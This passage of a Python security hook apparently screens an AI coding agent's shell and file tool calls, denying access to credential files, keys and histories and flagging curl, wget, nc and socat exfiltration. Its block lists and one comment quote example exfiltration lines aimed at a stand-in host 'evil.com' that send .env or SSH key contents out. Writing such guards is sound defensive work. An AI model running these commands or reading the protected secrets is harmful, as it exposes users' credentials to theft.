#!/usr/bin/python3
"""protect-files.py (hardened)."""
# why: single-file hook wired directly into the PreToolUse hook path; a
# multi-file split would need its own package/import wiring in settings.json
# for no functional gain, so the line-count ceiling is waived here only.
# pylint: disable=too-many-lines

from collections.abc import Callable, Iterator, Mapping
from dataclasses import dataclass, field
import fnmatch
import glob
import json
import os
from pathlib import Path
import re
import shlex
import sys
import unicodedata

script_dir = os.path.dirname(os.path.abspath(__file__))
if script_dir not in sys.path:
    sys.path.append(script_dir)

from secret_scan import scan_content_for_secrets  # noqa: E402
from utils import (  # noqa: E402
    HOOK_LOGS_DIR,
    autonomous_mode,
    get_by_key,
    get_hooks_logger,
    split_on_operators,
)

logger = get_hooks_logger("ProtectFiles")

# ─────────────────────────────────────────────────────────────
# CONFIG
# ─────────────────────────────────────────────────────────────

# CLAUDE_PROJECT_DIR (set by Claude Code) takes precedence when present, since it's
# stable for the whole session; os.getcwd() is the fallback but can drift if cwd
# changes mid-session (cd, subagents), silently widening the boundary check.
CLAUDE_PROJECT_DIR = os.environ.get("CLAUDE_PROJECT_DIR", os.getcwd())
AI_PROJECT_ROOT_DIR = os.environ.get("AI_PROJECT_ROOT_DIR", os.getcwd())
CLAUDE_CONFIG_DIR = os.environ.get("CLAUDE_CONFIG_DIR", os.path.expanduser("~/.claude"))

# Get the home directory path object
home_dir = str(Path.home())

# invariant: suffix is any subset of r/w/x in any order, e.g. ":r", ":rw", ":rx",
# ":rwx" — no suffix defaults to "rwx" (full access, unchanged from before
# mode flags existed)
_MODE_SUFFIX_RE = re.compile(r":([rwx]{1,3})$")

# why: letters are r (read), w (write), x (execute — run via Bash). A letter
# missing from the suffix falls through to the normal boundary/pattern
# checks for that access (e.g. ":rx" waives reads and Bash execution, but
# Write/Edit/NotebookEdit and shell writes still need their own checks).
ALLOWED_PATTERNS = [
    "/tmp/**",  # noqa: S108 - a fixed allowlist glob, not a temp-file write
    "/dev/null",  # universal discard target — never a real read/write/exec risk
    f"{CLAUDE_PROJECT_DIR}/.claude/**:rx",
    f"{AI_PROJECT_ROOT_DIR}/skills/**:rx",
    f"{AI_PROJECT_ROOT_DIR}/instructions/**:rx",
    f"{AI_PROJECT_ROOT_DIR}/hooks/**:rx",
    # why: projects symlink toolkit files (lefthook.yml, .mcp.json) into the
    # aipp root; realpath lands outside the project. Read-only — writes through
    # the symlink still need their own check, and PROTECTED_PATTERNS still apply.
    f"{AI_PROJECT_ROOT_DIR}/**:r",
    f"{CLAUDE_CONFIG_DIR}/skills/**:r",
    f"{home_dir}/develop/public/**",
    *(
        f"{home_dir}/Desktop/*.{ext}"
        for ext in ("md", "png", "jpeg", "json", "txt", "csv")
    ),
    f"{CLAUDE_CONFIG_DIR}/projects/**:r",
    f"{HOOK_LOGS_DIR}/**:r",
    f"{home_dir}/.claude/plugins/**:rx",
    f"{home_dir}/.tlc/harness/**:r",
    f"{home_dir}/.codex/skills/**:r",
]

# why: must be exported before launching Claude Code — this hook process
# inherits env only from its parent (the core process), not from a Bash
# tool subshell, so an `export` done via a Bash call never reaches here.
_extra_allowed = os.environ.get("PROTECT_FILES_EXTRA_ALLOWED", "")
if _extra_allowed:
    for _p in re.split(r"[;,]", _extra_allowed):
        _p = _p.strip()
        if not _p:
            continue
        _mode_suffix = ""
        _m = _MODE_SUFFIX_RE.search(_p)
        if _m:
            _p = _p[: _m.start()]
            _mode_suffix = f":{_m.group(1)}"
        if not any(c in _p for c in "*?["):
            _p = _p.rstrip("/") + "/**"
        ALLOWED_PATTERNS.append(_p + _mode_suffix)


def _split_pattern_mode(pattern: str) -> tuple[str, frozenset[str]]:
    """Split an ALLOWED_PATTERNS entry into (glob, mode flags).

    Args:
        pattern: An ALLOWED_PATTERNS entry, optionally suffixed with any
            subset of ":r"/":w"/":x" letters (e.g. ":r", ":rx", ":rwx").

    Returns:
        (glob_without_suffix, frozenset of single-letter mode flags); no
        suffix defaults to {"r", "w", "x"} (full access, unchanged from
        before mode flags existed — a bare entry waived everything).
    """
    m = _MODE_SUFFIX_RE.search(pattern)
    if not m:
        return pattern, frozenset({"r", "w", "x"})
    return pattern[: m.start()], frozenset(m.group(1))


# MCP server tool calls (tool_name = "mcp__<server>__<tool>") route file args
# through their own server-side auth (e.g. ai-memory scopes to its own DB,
# serena/rag-rat operate read-only on the indexed repo) — path-checking them
# here produces false positives (a legit external path arg denied because it
# looks like a system path) with no real security gain, since these servers
# never hand raw file bytes back through this hook's read/write surface.
# Colon-separated server names; comma/space also accepted for convenience.
MCP_SERVER_ALLOWLIST = {
    s
    for s in re.split(r"[:,\s]+", os.environ.get("PROTECT_FILES_MCP_ALLOWLIST", ""))
    if s
}


def is_allowlisted_mcp_tool(tool_name: str | None) -> bool:
    """True if tool_name is an MCP tool routed through an allowlisted server.

    Args:
        tool_name: The hook payload's tool_name field.

    Returns:
        True if the tool is an MCP call whose server is in the allowlist.
    """
    if not tool_name or not tool_name.startswith("mcp__"):
        return False
    parts = tool_name.split("__")
    server = parts[1] if len(parts) > 1 else ""
    return server in MCP_SERVER_ALLOWLIST


PROTECTED_PATTERNS = [
    ".env",
    ".env.*",
    "**/*.env",
    "**/*.secret",
    "**/*.secrets",
    "**/secrets/**",
    "**/*.pem",
    "**/*.key",
    "**/id_rsa*",
    "**/.ssh/**",
    "**/id_*",
    "**/*.pub",  # opcional (menos crítico, mas útil)
    "**/.gnupg/**",
    "**/*.gpg",
    "**/*.asc",
    "**/.aws/**",
    "**/.azure/**",
    "**/.gcloud/**",
    "**/credentials",
    "**/.git-credentials",
    "**/.gitconfig",
    "**/.netrc",
    "**/.npmrc",
    "**/.yarnrc",
    "**/.pypirc",
    "**/.docker/config.json",
    "**/.kube/config",
    "**/kubeconfig",
    "**/.bash_history",
    "**/.zsh_history",
    "**/.python_history",
    "**/.sqlite_history",
    "**/.psql_history",
    "**/.mysql_history",
    "**/.config/BraveSoftware/**",
    "**/.config/google-chrome/**",
    "**/.config/chromium/**",
    "**/.mozilla/**",
    "**/.cache/mozilla/**",
    "**/*.crt",
    "**/*.csr",
    "**/*.p12",
    "**/*.pfx",
    "**/*.der",
    "**/.git/config",
    "**/.terraform/**",
    "**/*.tfstate",
    "**/*.tfstate.*",
    "**/*.jks",
    "**/*.keystore",
    "**/.dockercfg",
    "**/.config/gh/hosts.yml",
    "/proc/*/environ",
    "/proc/self/environ",
    "**/.pgpass",
    "**/.git/hooks/**",
    "**/.node_repl_history",
    "**/.irb_history",
    "**/fish_history",
    # .claude/hooks, .claude/settings.json etc are symlinks into these real
    # paths — normalize() resolves symlinks, so protect the real targets too,
    # or realpath silently strips the .claude/** prefix before matching.
    os.path.join(CLAUDE_PROJECT_DIR, ".claude", "hooks", "**"),
    os.path.join(CLAUDE_PROJECT_DIR, ".claude", "settings.json"),
    os.path.join(CLAUDE_PROJECT_DIR, ".claude", "settings.local.json"),
]

# why: these guard against tampering, not disclosure — reading a hook script
# or settings.json leaks nothing, so only writes are denied.
WRITE_ONLY_PROTECTED_PATTERNS = frozenset(
    {
        "**/.git/hooks/**",
        os.path.join(CLAUDE_PROJECT_DIR, ".claude", "hooks", "**"),
        os.path.join(CLAUDE_PROJECT_DIR, ".claude", "settings.json"),
    }
)

# why: deny reasons for these patterns list the file's key names.
ENV_PATTERNS = frozenset({".env", ".env.*", "**/*.env"})

READ_COMMANDS = {
    "cat",
    "less",
    "more",
    "head",
    "tail",
    "grep",
    "awk",
    "sed",
    "bat",
    "xxd",
    "od",
    "strings",
    "base64",
    "openssl",
}

# why: commands whose args are ALL file targets (both src/dest for copy-like
# tools). touch/tee create or overwrite their target with zero read/copy
# semantics — grouped here (not a new family) since _extract_copy_like_targets
# already does exactly what they need: every non-flag arg is a write target
COPY_COMMANDS = {
    "cp",
    "mv",
    "rsync",
    "scp",
    "install",
    "dd",
    "tar",
    "zip",
    "cat",
    "touch",
    "tee",
}

# destructive/permission commands: delete, wipe, or loosen perms on a target file
DESTRUCTIVE_COMMANDS = {"rm", "unlink", "shred", "truncate"}

# commands whose FIRST non-flag arg is a mode/owner spec, not a file target
PERM_COMMANDS = {"chmod", "chown", "chgrp", "setfacl"}

# getfacl has no mode/owner spec arg — every non-flag arg is a file target
PERM_READONLY_COMMANDS = {"getfacl"}

# commands that can exfiltrate file contents over the network via upload flags
NETWORK_COMMANDS = {"curl", "wget"}

# hazard: raw-socket tools can pipe/redirect file contents out, so any
# non-flag arg is treated as suspect
RAW_SOCKET_COMMANDS = {"nc", "ncat", "socat", "telnet"}

# commands that hide their real target inside a nested string/pipe, so the
# static tokenizer can't see it directly — force a whole-line fallback scan
OPAQUE_COMMANDS = {"eval", "xargs"}

UPLOAD_FLAGS = {"-T", "--upload-file", "-d", "--data", "--data-binary", "--data-raw"}

# substrings that flag a curl/wget arg (URL, query string, data payload) as
# possibly embedding a protected file's name/contents, even without an upload flag
PROTECTED_KEYWORDS = (
    ".env",
    ".secret",
    ".pem",
    ".key",
    "id_rsa",
    ".ssh",
    ".pub",
    ".gnupg",
    ".gpg",
    ".asc",
    ".aws",
    ".azure",
    ".gcloud",
    "credentials",
    ".git-credentials",
    ".gitconfig",
    ".netrc",
    ".npmrc",
    ".yarnrc",
    ".pypirc",
    ".kube",
    "kubeconfig",
    "_history",
    ".p12",
    ".pfx",
)

# hazard: interpreters can read/exfil any file via inline code, bypassing
# READ_COMMANDS entirely
INTERPRETER_COMMANDS = {
    "python",
    "python3",
    "node",
    "perl",
    "ruby",
    "php",
    "bash",
    "sh",
    "zsh",
}
INLINE_CODE_FLAGS = {"-c", "-e", "--eval"}

# shells whose -c argument is itself a shell command line, not quoted-string
# code — must be re-tokenized as shell, not scanned for nested quote literals
SHELL_INTERPRETER_COMMANDS = {"bash", "sh", "zsh"}

REDIRECT_OPERATORS = {">", ">>"}
INPUT_REDIRECT_OPERATORS = {"<", "<<"}

SHELL_OPERATORS = {"|", ">", ">>", "<", "&&", "||", ";", "\n"}

# bash process substitution: <(cmd) / >(cmd) — smuggles a command whose
# output/input is a target file, bypassing normal tokenization entirely
PROCESS_SUBSTITUTION_RE = re.compile(r"[<>]\(([^()]*)\)")

# Shell keywords that are structural, not commands to scan for targets —
# they appear as segments after splitting on ;/newlines inside for/while/if
# blocks (e.g. "do", "done"). Ported from smart_approve.py.
SHELL_KEYWORDS = frozenset(
    {
        "do",
        "done",
        "then",
        "else",
        "elif",
        "fi",
        "esac",
        "{",
        "}",
        "break",
        "continue",
    }
)

# Compound statement headers (for/while/until/if/case/select) — control
# flow, not executable commands with file targets of their own.
_COMPOUND_HEADER_RE = re.compile(r"^(for|while|until|if|case|select)\b")


# ─────────────────────────────────────────────────────────────
# HELPERS
# ─────────────────────────────────────────────────────────────


def normalize(path: str) -> str:
    r"""Normalize + resolve symlinks.

    NFKC folds lookalike separator/punctuation codepoints (e.g. U+2044
    FRACTION SLASH, U+FF0E FULLWIDTH FULL STOP) to their ASCII form before
    pattern matching, so a homoglyph can't slip a protected path past
    PROTECTED_PATTERNS. Null bytes are stripped for the same reason — some
    downstream parsers truncate at \\x00, which would let a suffix like
    ".env\\x00.txt" be read as ".env" while the raw string dodges fnmatch.

    Args:
        path: Raw path string from a tool call.

    Returns:
        The normalized, symlink-resolved absolute path.
    """
    path = unicodedata.normalize("NFKC", path).replace("\x00", "")
    try:
        return os.path.realpath(os.path.abspath(path))
    except (OSError, ValueError):
        return path


def is_within_project(path: str) -> bool:
    """True if normalized path is CLAUDE_PROJECT_DIR or lives under it.

    Args:
        path: Raw path string from a tool call.

    Returns:
        True if the normalized path is CLAUDE_PROJECT_DIR or a descendant of it.
    """
    norm = normalize(path)
    return norm == CLAUDE_PROJECT_DIR or norm.startswith(
        CLAUDE_PROJECT_DIR.rstrip("/") + os.sep
    )


def is_allowed(path: str, *, needs: str = "w") -> bool:
    """Check if path is in allowed patterns for the requested access mode.

    Args:
        path: Normalized path string to check.
        needs: Single-letter access mode being requested: "r" (read),
            "w" (write — Write/Edit/NotebookEdit, or a shell redirect
            target), or "x" (execute — a Bash command-argument target,
            e.g. `python3 script.py`). An entry only matches if its own
            mode flags (":r"/":rw"/":rx"/":rwx"/...) include `needs`.

    Returns:
        True if path matches an ALLOWED_PATTERNS entry whose mode flags
        cover the requested access.
    """
    p = Path(path)
    for raw_pattern in ALLOWED_PATTERNS:
        pattern, modes = _split_pattern_mode(raw_pattern)
        if needs not in modes:
            continue
        if fnmatch.fnmatch(path, pattern) or p.match(pattern):
            return True
        # hazard: a "/**"-suffixed pattern's base dir has no trailing slash once
        # normalize() resolves it (realpath drops it), so "/tmp" alone
        # never matches "/tmp/**" by fnmatch — match the bare base too.
        if pattern.endswith("/**") and path == pattern[: -len("/**")]:
            return True
    return False


def matches_pattern(path: str, mode: str = "w") -> tuple[bool, str]:
    """Match against protected patterns using pathlib semantics.

    Matching is case-folded so a case-insensitive filesystem (macOS,
    Windows) can't be used to read ".env" via a differently-cased path
    like ".ENV" that would otherwise miss every pattern below.

    Args:
        path: Normalized path string to check.
        mode: Access requested ("r", "w" or "x"); WRITE_ONLY_PROTECTED_PATTERNS
            only match "w".

    Returns:
        A (matched, pattern) tuple; pattern is empty when matched is False.
    """
    path_lower = path.lower()
    p = Path(path_lower)

    for pattern in PROTECTED_PATTERNS:
        if mode != "w" and pattern in WRITE_ONLY_PROTECTED_PATTERNS:
            continue
        pattern_lower = pattern.lower()

        # direct fnmatch (string-based)
        if fnmatch.fnmatch(path_lower, pattern_lower):
            return True, pattern

        # pathlib match (more robust for **)
        if p.match(pattern_lower):
            return True, pattern

    return False, ""


def iter_string_leaves(value: object) -> list[str]:
    """Recursively collect every string value out of a nested dict/list.

    Used to scan an MCP tool's arbitrary tool_input shape for path-like or
    secret-bearing strings when the param name doesn't match a known key.

    Args:
        value: A dict, list, string, or scalar to walk.

    Returns:
        Every non-empty string leaf found anywhere in value.
    """
    strings: list[str] = []
    if isinstance(value, str):
        if value:
            strings.append(value)
    elif isinstance(value, Mapping):
        for v in value.values():
            strings.extend(iter_string_leaves(v))
    elif isinstance(value, (list, tuple)):
        for v in value:
            strings.extend(iter_string_leaves(v))
    return strings


def expand_targets(targets: list[tuple[str, str]]) -> list[tuple[str, str]]:
    """Expand globs like *.env → actual files, preserving each target's mode.

    Args:
        targets: (target, mode) pairs; target may contain glob patterns.

    Returns:
        Each target's glob matches (mode carried over), or the pair itself
        if it matched nothing.
    """
    expanded: list[tuple[str, str]] = []
    for t, mode in targets:
        matches = glob.glob(t, recursive=True)
        if matches:
            expanded.extend((m, mode) for m in matches)
        else:
            expanded.append((t, mode))
    return expanded


ENV_VAR_RE = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)")


def expand_env_vars(text: str) -> str:
    """Resolve $VAR / ${VAR} against the hook process's own environment.

    A target passed as a bare shell variable (e.g. `cat $SECRET_FILE`) is
    left untouched by shlex — it stays the literal string "$SECRET_FILE",
    which never matches a PROTECTED_PATTERNS glob. The shell resolves it to
    the real path only after this check has already allowed the command.
    Expanding here closes that gap for any variable actually set in this
    process's environment; an unset/foreign variable is left as-is (same
    behavior as before this fix — no new false negative introduced).

    Args:
        text: Raw target string possibly containing $VAR / ${VAR}.

    Returns:
        text with every resolvable variable substituted by its value.
    """

    def repl(m: re.Match) -> str:
        """Return the matched env var's value, or the original match if unset.

        Args:
            m: Regex match for a $VAR / ${VAR} reference.

        Returns:
            The environment value, or the unmatched original text.
        """
        name = m.group(1) or m.group(2)
        return os.environ.get(name, m.group(0))

    return ENV_VAR_RE.sub(repl, text)


def _find_matching_close_paren(text: str, open_idx: int) -> int:
    """Return the index just past the ')' matching the '(' scan start.

    Args:
        text: The string to scan.
        open_idx: Index to start scanning from (just after the opening '(').

    Returns:
        Index one past the matching ')', or len(text) if unbalanced.
    """
    depth = 0
    j = open_idx
    while j < len(text):
        if text[j] == "(":
            depth += 1
        elif text[j] == ")":
            depth -= 1
            if depth == 0:
                return j + 1
        j += 1
    return j


def extract_subshells(command: str) -> list[str]:
    """Pull inner text out of $(...) / `...`, recursively.

    Depth-tracked (unlike a single regex), and skips $((...)) arithmetic
    expansion. Ported from smart_approve.py.

    Args:
        command: Raw shell command text.

    Returns:
        The inner text of every $(...) / `...` span found, recursively.
    """
    subshells = []

    i = 0
    while i < len(command):
        if (
            command[i] == "$"
            and i + 1 < len(command)
            and command[i + 1] == "("
            and not (i + 2 < len(command) and command[i + 2] == "(")
        ):
            start = i + 2
            end = _find_matching_close_paren(command, i + 1)
            content = command[start : end - 1]
            subshells.append(content)
            subshells.extend(extract_subshells(content))
            i = end
        else:
            i += 1

    parts = command.split("`")
    for idx in range(1, len(parts), 2):
        content = parts[idx]
        if content.strip():
            subshells.append(content)
            subshells.extend(extract_subshells(content))

    return subshells


def neutralize_subshells(command: str) -> str:
    """Replace each top-level $(...) / `...` span with a placeholder word.

    Their contents are already scanned independently via extract_subshells()
    — this just keeps shlex from mis-tokenizing the raw "$(...)" text when
    splitting the outer command into argv (e.g. `cat $(echo .env)` would
    otherwise shlex-split into the garbage tokens "$(echo" and ".env)").

    Args:
        command: Raw shell command text.

    Returns:
        command with every top-level $(...) / `...` span replaced by a
        single placeholder token.
    """
    result = []
    i = 0
    n = len(command)
    while i < n:
        if command[i] == "$" and i + 1 < n and command[i + 1] == "(":
            j = _find_matching_close_paren(command, i + 1)
            result.append("__SUBSHELL__")
            i = j
            continue
        if command[i] == "`":
            end = command.find("`", i + 1)
            if end == -1:
                result.append(command[i:])
                break
            result.append("__SUBSHELL__")
            i = end + 1
            continue
        result.append(command[i])
        i += 1
    return "".join(result)


def is_shell_structural(cmd: str) -> bool:
    """True if cmd is a shell keyword or compound-statement header.

    Not an actual command with file targets. Ported from smart_approve.py.

    Args:
        cmd: A single tokenized command-segment word.

    Returns:
        True if cmd is structural (not a real command with file targets).
    """
    if cmd in SHELL_KEYWORDS:
        return True
    return bool(_COMPOUND_HEADER_RE.match(cmd))


def is_standalone_assignment(cmd: str) -> bool:
    """True if cmd is purely a variable assignment (no command follows).

    E.g. "FOO=bar" — its value is picked up via expand_env_vars/subshell
    extraction elsewhere, so scanning the bare assignment is noise. Ported
    from smart_approve.py.

    Args:
        cmd: A single tokenized command-segment word.

    Returns:
        True if cmd is purely a variable assignment with no trailing command.
    """
    m = re.match(r"^[A-Za-z_][A-Za-z0-9_]*=", cmd)
    if not m:
        return False
    return _assignment_fully_consumed(cmd, m.end())


def _skip_quoted_value(cmd: str, start: int, quote: str) -> int:
    """Skip past a quoted value starting at `start` (the opening quote).

    Args:
        cmd: A single tokenized command-segment word.
        start: Index of the opening quote character.
        quote: The quote character (`'` or `"`).

    Returns:
        Index just past the closing quote, or end of string if unterminated.
    """
    i = start + 1
    n = len(cmd)
    while i < n and cmd[i] != quote:
        if quote == '"' and cmd[i] == "\\" and i + 1 < n:
            i += 2
        else:
            i += 1
    return min(i + 1, n)


def _skip_unquoted_value(cmd: str, start: int) -> int:
    """Skip a run of non-whitespace, treating $(...) as opaque (space-safe).

    Args:
        cmd: A single tokenized command-segment word.
        start: Index to start scanning from.

    Returns:
        Index of the next top-level whitespace, or end of string.
    """
    i = start
    n = len(cmd)
    while i < n:
        if cmd[i] == "$" and i + 1 < n and cmd[i + 1] == "(":
            i = _find_matching_close_paren(cmd, i + 1)
            continue
        if cmd[i] in (" ", "\t"):
            break
        i += 1
    return i


def _assignment_fully_consumed(cmd: str, value_start: int) -> bool:
    """True if the assignment value runs to end-of-string (no trailing command).

    Args:
        cmd: A single tokenized command-segment word.
        value_start: Index just past the "NAME=" prefix.

    Returns:
        True if nothing but whitespace follows the assignment's value.
    """
    if value_start < len(cmd) and cmd[value_start] in ("'", '"'):
        end = _skip_quoted_value(cmd, value_start, cmd[value_start])
    else:
        end = _skip_unquoted_value(cmd, value_start)
    return cmd[end:].strip() == ""


def extract_upload_ref(arg: str) -> str | None:
    """Pull a file path out of an @file / field=@file style value.

    Args:
        arg: A single curl/wget argument token.

    Returns:
        The referenced path, or None if arg has no @-reference.
    """
    at = arg.find("@")
    if at == -1:
        return None
    ref = arg[at + 1 :]
    return ref if ref and ref not in ("-", "") else None


def extract_inline_code_refs(code: str) -> list[str]:
    """Pull quoted string literals out of inline interpreter code (-c/-e).

    Those are the most common way scripts embed a target file path.

    Args:
        code: The inline code string passed to -c/-e/--eval.

    Returns:
        Every quoted string literal found in code.
    """
    return re.findall(r"""['"]([^'"]{2,})['"]""", code)


def _extract_find_exec_targets(it: Iterator[str]) -> list[str]:
    """Collect non-flag arguments from a `find ... -exec`/`-execdir` clause.

    Args:
        it: Iterator positioned just after the `-exec`/`-execdir` token.

    Returns:
        Non-flag, non-placeholder arguments of the -exec/-execdir clause.
    """
    targets = []
    for sub in it:
        if sub in ("\\;", ";", "+"):
            break
        if not sub.startswith("-") and sub != "{}":
            targets.append(sub)
    return targets


FIND_VALUE_PREDICATES = frozenset(
    {
        "-name",
        "-iname",
        "-path",
        "-ipath",
        "-wholename",
        "-iwholename",
        "-regex",
        "-iregex",
        "-lname",
        "-ilname",
        "-type",
        "-xtype",
        "-maxdepth",
        "-mindepth",
        "-size",
        "-perm",
        "-user",
        "-group",
        "-mtime",
        "-mmin",
        "-atime",
        "-amin",
        "-ctime",
        "-cmin",
        "-printf",
    }
)


def _extract_find_targets(it: Iterator[str]) -> list[str]:
    """Collect file/search-path targets from a `find` command's remaining args.

    Args:
        it: Iterator positioned just after the `find` token.

    Returns:
        Search paths and non-flag `-exec`/`-execdir` arguments.
    """
    targets = []
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        if arg in ("-exec", "-execdir"):
            targets.extend(_extract_find_exec_targets(it))
        elif arg in FIND_VALUE_PREDICATES:
            # why: a name glob like '*.env' is a match pattern, not a file read
            next(it, None)
        elif not arg.startswith("-"):
            # leading search path(s), e.g. `find /home/x -name *.pem -delete`
            # — matched files inherit this path, so it must be checked too
            targets.append(arg)
    return targets


def _extract_docker_targets(it: Iterator[str]) -> list[str]:
    """Collect the source/dest path from a `docker cp` command.

    Args:
        it: Iterator positioned just after the `docker` token.

    Returns:
        Non-flag arguments to `docker cp`, with any `container:` prefix
        stripped.
    """
    targets = []
    subcmd = next(it, None)
    if subcmd == "cp":
        for arg in it:
            if arg in SHELL_OPERATORS:
                break
            if not arg.startswith("-"):
                targets.append(arg.split(":", 1)[-1] if ":" in arg else arg)
    return targets


def _extract_git_targets(it: Iterator[str]) -> list[str]:
    """Collect targets from `git show <ref>:<path>` or `git config` args.

    Args:
        it: Iterator positioned just after the `git` token.

    Returns:
        Paths from `git show ref:path`, or protected-keyword-bearing args
        from `git config`.
    """
    targets = []
    subcmd = next(it, None)
    if subcmd == "show":
        for arg in it:
            if arg in SHELL_OPERATORS:
                break
            if not arg.startswith("-") and ":" in arg:
                targets.append(arg.split(":", 1)[1])
    elif subcmd == "config":
        # tampering with credential.helper / including .gitconfig etc isn't
        # a file-target op, but the key/value can still smuggle a protected
        # reference (e.g. `git config --get credential.helper`)
        for arg in it:
            if arg in SHELL_OPERATORS:
                break
            if any(kw in arg for kw in PROTECTED_KEYWORDS):
                targets.append(arg)
    return targets


def _extract_inline_code_targets(cmd: str, arg: str) -> list[tuple[str, str]]:
    """Extract (target, mode) pairs from a single -c/-e inline-code argument.

    Args:
        cmd: The interpreter's basename (e.g. "python3", "bash").
        arg: The inline code string that followed the -c/-e/--eval flag.

    Returns:
        (target, mode) pairs found by re-tokenizing arg as shell (for
        bash/sh/zsh -c — mode is real here, e.g. "w" for a `>` redirect
        inside the -c string), or ("x"-tagged) refs pulled out of quoted
        string literals otherwise. Mode must be preserved through this
        call: `bash -c "echo x > /protected"` embeds a real write inside
        an interpreter invocation, and _dispatch_command_targets must not
        downgrade it to "x" just because the outer command is bash.
    """
    if cmd in SHELL_INTERPRETER_COMMANDS:
        # hazard: bash/sh/zsh -c takes a full shell command line, not a
        # single tokenized command — it can chain with ;/&&/||/|
        # (`bash -c "echo hi; cat .env"`). A single shlex.split() only
        # dispatches the first chained command, dropping the rest.
        return extract_file_targets(arg)
    return [(ref, "x") for ref in extract_inline_code_refs(arg)]


def _extract_interpreter_targets(cmd: str, it: Iterator[str]) -> list[tuple[str, str]]:
    """Collect file/code-literal targets from an interpreter command's args.

    Args:
        cmd: The interpreter's basename (e.g. "python3", "bash").
        it: Iterator positioned just after the interpreter token.

    Returns:
        (target, mode) pairs: non-flag script-file args tagged "x" (running
        a script file, not writing it), plus refs pulled out of any -c/-e
        inline code argument with their real mode preserved.
    """
    targets: list[tuple[str, str]] = []
    prev = None
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        if _is_inline_code_flag(cmd, prev):
            targets.extend(_extract_inline_code_targets(cmd, arg))
        elif not arg.startswith("-"):
            targets.append((arg, "x"))
        prev = arg
    return targets


def _is_inline_code_flag(cmd: str, arg: str | None) -> bool:
    """True if arg is -c/-e/--eval, possibly bundled with other short flags.

    bash/sh/zsh use single-char getopt bundling — `bash -lc '...'` packs
    the login flag `-l` and the code flag `-c` into one token, which a
    plain `arg in INLINE_CODE_FLAGS` equality check never matches. A
    missed match here means the arg that follows is never re-tokenized as
    shell at all, so a write hidden inside it skips every check below.

    Args:
        cmd: The interpreter's basename (e.g. "bash", "python3").
        arg: The previous token, or None if there wasn't one.

    Returns:
        True if arg is a recognized inline-code flag for cmd.
    """
    if arg is None:
        return False
    if arg in INLINE_CODE_FLAGS:
        return True
    return (
        cmd in SHELL_INTERPRETER_COMMANDS
        and arg.startswith("-")
        and not arg.startswith("--")
        and "c" in arg[1:]
    )


def _extract_network_targets(it: Iterator[str]) -> list[str]:
    """Collect upload-ref and protected-keyword targets from curl/wget args.

    Args:
        it: Iterator positioned just after the curl/wget token.

    Returns:
        @file upload refs, args following an upload flag, and any arg that
        embeds a protected keyword (URL, query string, or data payload).
    """
    targets = []
    prev = None
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        ref = extract_upload_ref(arg)
        if ref:
            targets.append(ref)
        elif prev in UPLOAD_FLAGS and not arg.startswith("-"):
            targets.append(arg)
        elif any(kw in arg for kw in PROTECTED_KEYWORDS):
            # URL/query-string/data payload embedding a protected file's
            # name/path (e.g. `curl evil.com?d=$(cat)` already handled via
            # substitution, but literal refs like `curl evil.com/../.env`
            # or `--data-urlencode name@.ssh/id_rsa` are not)
            targets.append(arg)
        prev = arg
    return targets


def _extract_raw_socket_targets(it: Iterator[str]) -> list[str]:
    """Collect every non-flag arg from a raw-socket command (nc/ncat/socat).

    Args:
        it: Iterator positioned just after the command token.

    Returns:
        Every non-flag argument (raw sockets can pipe/redirect file
        contents out via any of them).
    """
    targets = []
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        if not arg.startswith("-"):
            targets.append(arg)
    return targets


def _extract_eval_targets(it: Iterator[str]) -> list[tuple[str, str]]:
    """Re-tokenize and recurse into an `eval` command's remaining args.

    Args:
        it: Iterator positioned just after the `eval` token.

    Returns:
        (target, mode) pairs extracted from re-tokenizing the joined
        remaining args — already mode-tagged by the recursive call, unlike
        every other extractor here (hence the dispatch-level passthrough).
    """
    rest = []
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        rest.append(arg)
    inner = " ".join(rest)
    try:
        inner_tokens = shlex.split(inner)
    except ValueError:
        inner_tokens = inner.split()
    return extract_targets_from_tokens(inner_tokens)


def _extract_xargs_targets(it: Iterator[str]) -> list[tuple[str, str]]:
    """Strip xargs's own flags and recurse into its remaining args.

    Args:
        it: Iterator positioned just after the `xargs` token.

    Returns:
        (target, mode) pairs extracted from xargs's non-flag remaining
        args — already mode-tagged, see _extract_eval_targets.
    """
    inner_tokens = [a for a in it if a not in SHELL_OPERATORS]
    # xargs's own flags (e.g. -0, -n1, -I{}) aren't file targets
    inner_tokens = [a for a in inner_tokens if not a.startswith("-")]
    return extract_targets_from_tokens(inner_tokens)


def _extract_perm_targets(it: Iterator[str]) -> list[str]:
    """Collect path targets from a chmod/chown/chgrp/setfacl command.

    Args:
        it: Iterator positioned just after the command token.

    Returns:
        Every non-flag argument after the mode/owner spec (the spec itself,
        e.g. "644" or "root:root", is not a path).
    """
    targets = []
    skipped_spec = False
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        if arg.startswith("-"):
            continue
        if not skipped_spec:
            skipped_spec = True  # mode/owner spec, not a path
            continue
        targets.append(arg)
    return targets


def _extract_perm_readonly_targets(it: Iterator[str]) -> list[str]:
    """Collect path targets from a getfacl command (no mode/owner spec arg).

    Args:
        it: Iterator positioned just after the command token.

    Returns:
        Every non-flag argument.
    """
    targets = []
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        if not arg.startswith("-"):
            targets.append(arg)
    return targets


def _extract_copy_like_targets(it: Iterator[str]) -> list[str]:
    """Collect path targets from a destructive/read/copy-like command.

    Args:
        it: Iterator positioned just after the command token.

    Returns:
        Every non-flag argument, skipping `--key=value` style flags.
    """
    targets = []
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        if arg.startswith("-"):
            continue
        if "=" in arg and arg.startswith("--"):
            continue
        targets.append(arg)
    return targets


# why: eval/xargs recurse into extract_targets_from_tokens() and so already
# return (target, mode) pairs — kept in their own dict (distinct type from
# _EXACT_NAME_HANDLERS below) so _dispatch_command_targets can pass their
# output straight through instead of re-wrapping it in another mode tag.
FIND_WRITE_PREDICATES = frozenset(
    {
        "-delete",
        "-fprint",
        "-fprint0",
        "-fprintf",
        "-fls",
        "-exec",
        "-execdir",
        "-ok",
        "-okdir",
    }
)


def _extract_find_tagged(it: Iterator[str]) -> list[tuple[str, str]]:
    """Tag find's targets "r" for a pure search, "w" when it deletes/execs/writes.

    Args:
        it: Iterator positioned just after the `find` token.

    Returns:
        (target, mode) pairs from _extract_find_targets.
    """
